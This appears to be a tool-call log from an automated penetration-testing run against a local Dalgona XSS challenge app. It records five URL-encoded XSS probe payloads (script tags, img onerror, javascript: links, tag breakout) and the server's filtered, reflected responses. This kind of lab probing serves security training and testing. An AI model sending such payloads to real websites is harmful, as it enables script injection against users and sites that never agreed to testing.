# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: capital_xss_filter_probes_5
- **Call ID**: 3IyzNOnSRSHcMYkP0MLK1lQKRv2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32836
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: |-
    /page?name=alert%28%27XSS%27%29
    /page?name=%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3D%22alert%28String.fromCharCode%2888%2C83%2C83%29%29%22%3E
    /page?name=%3Ca%20href%3D%22javascript%3Aalert%28%27XSS%27%29%22%3Eclick%3C%2Fa%3E
    /page?name=%3C%2Fdiv%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E%3Cdiv%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /page?name=%3Cimg%20src%3Dx%20onerror%3D%22alert%28String.fromCharCode%2888%2C83%2C83%29%29%22%3E -> Status: 200, Size: 953 bytes
[info] [2/5] /page?name=%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E -> Status: 200, Size: 912 bytes
[info] [1/5] /page?name=alert%28%27XSS%27%29 -> Status: 200, Size: 907 bytes
[info] [4/5] /page?name=%3Ca%20href%3D%22javascript%3Aalert%28%27XSS%27%29%22%3Eclick%3C%2Fa%3E -> Status: 200, Size: 932 bytes
[info] [5/5] /page?name=%3C%2Fdiv%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E%3Cdiv%3E -> Status: 200, Size: 923 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3996769857.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3D%22alert%28String.fromCharCode%2888%2C83%2C83%29%29%22%3E
Status: 200
Size: 953 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:25:55 GMT
Content-Length: 953


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<img src=x onerror="alert(String.fromCharCode(88,83,83))">">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E
Status: 200
Size: 912 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:25:55 GMT
Content-Length: 912


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<>alert("XSS")</>">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=alert%28%27XSS%27%29
Status: 200
Size: 907 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:25:55 GMT
Content-Length: 907


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert('XSS')">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Ca%20href%3D%22javascript%3Aalert%28%27XSS%27%29%22%3Eclick%3C%2Fa%3E
Status: 200
Size: 932 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:25:56 GMT
Content-Length: 932


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<a href="java:alert('XSS')">click</a>">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3C%2Fdiv%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E%3Cdiv%3E
Status: 200
Size: 923 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:25:56 GMT
Content-Length: 923


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="</div><>alert('XSS')</><div>">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%3Cimg%20src%3Dx%20onerror%3D%22al...   200      953       
[info] 2      /page?name=%3Cscript%3Ealert%28%22XSS%22%29%3...   200      912       
[info] 1      /page?name=alert%28%27XSS%27%29                    200      907       
[info] 4      /page?name=%3Ca%20href%3D%22javascript%3Aaler...   200      932       
[info] 5      /page?name=%3C%2Fdiv%3E%3Cscript%3Ealert%28%2...   200      923       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
